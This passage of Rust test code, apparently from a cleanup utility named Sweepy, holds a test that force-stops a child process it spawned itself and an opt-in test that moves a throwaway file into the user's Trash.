        std::thread::spawn(move || { let _ = child.wait_with_output(); }); // reap it, so it doesn't linger as a zombie
        std::thread::sleep(std::time::Duration::from_millis(300)); // let the trap be set
        let started = exec(crate::hidden("/bin/ps").args(["-o", "lstart=", "-p", &pid.to_string()]).env("LC_ALL", "C")).unwrap().split_whitespace().collect::<Vec<_>>().join(" ");
        let a = Action::Kill { pid, started };
        assert!(run(&a, Path::new("/"), "").unwrap().starts_with("Force-stopped"));
    }
}

#[cfg(test)]
mod trash_test {
    /// Moves one small file into your real Trash. Run on purpose: cargo test -- --ignored
    #[test]
    #[ignore]
    fn careful_items_land_in_the_trash() {
        let home = std::path::PathBuf::from(std::env::var("HOME").unwrap());
        let f = home.join(".cache/sweepy-trash-test.txt");
        std::fs::create_dir_all(f.parent().unwrap()).unwrap();
        std::fs::write(&f, "Sweepy test file, safe to delete").unwrap();
        let a = super::Action::Trash { paths: vec![f.to_string_lossy().into_owned()] };
        super::run(&a, &home, "").unwrap();
        assert!(!f.exists(), "moved out of place (listing ~/.Trash itself needs Full Disk Access, so the test doesn't)");
    }
}
